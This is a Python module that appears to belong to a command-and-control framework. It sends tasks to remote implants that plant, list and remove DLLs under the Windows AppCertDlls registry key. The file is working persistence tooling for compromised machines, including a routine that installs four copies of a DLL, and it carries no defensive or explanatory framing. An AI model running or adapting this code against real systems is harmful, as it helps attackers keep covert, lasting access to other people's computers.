"""
AppCert Persistence — AppCert DLL persistence
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class AppCertPersistence:
    """
    AppCert DLL persistence module
    
    Methods:
    - AppCert DLL installation
    - AppCert removal
    - AppCert enumeration
    - AppCert via registry
    """
    
    # Registry paths for AppCert
    APPCERT_DLLS = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Control\\Session Manager\\AppCertDlls"
    
    @staticmethod
    def install(implant_id: str, name: str, dll_path: str) -> Optional[int]:
        """
        Install AppCert DLL
        
        Args:
            implant_id: Beacon ID
            name: Value name
            dll_path: DLL path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{AppCertPersistence.APPCERT_DLLS}" /v "{name}" /t REG_SZ /d "{dll_path}" /f'
        )
    
    @staticmethod
    def remove(implant_id: str, name: str) -> Optional[int]:
        """
        Remove AppCert DLL
        
        Args:
            implant_id: Beacon ID
            name: Value name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg delete "{AppCertPersistence.APPCERT_DLLS}" /v "{name}" /f'
        )
    
    @staticmethod
    def list(implant_id: str) -> Optional[int]:
        """
        List AppCert DLLs
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg query "{AppCertPersistence.APPCERT_DLLS}"'
        )
    
    @staticmethod
    def install_all(implant_id: str, dll_path: str) -> Dict[str, Optional[int]]:
        """
        Install multiple AppCert DLLs
        
        Args:
            implant_id: Beacon ID
            dll_path: DLL path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        names = ["AppCert", "AppCert2", "AppCert3", "AppCert4"]
        for name in names:
            results[name] = AppCertPersistence.install(implant_id, name, dll_path)
        return results
    
    @staticmethod
    def remove_all(implant_id: str) -> Dict[str, Optional[int]]:
        """
        Remove all AppCert DLLs
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["remove"] = manager.add_task(
            implant_id,
            f'reg delete "{AppCertPersistence.APPCERT_DLLS}" /f'
        )
        return results
    
    @staticmethod
    def check_existing(implant_id: str) -> Optional[int]:
        """
        Check if AppCert DLLs exist
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return AppCertPersistence.list(implant_id)
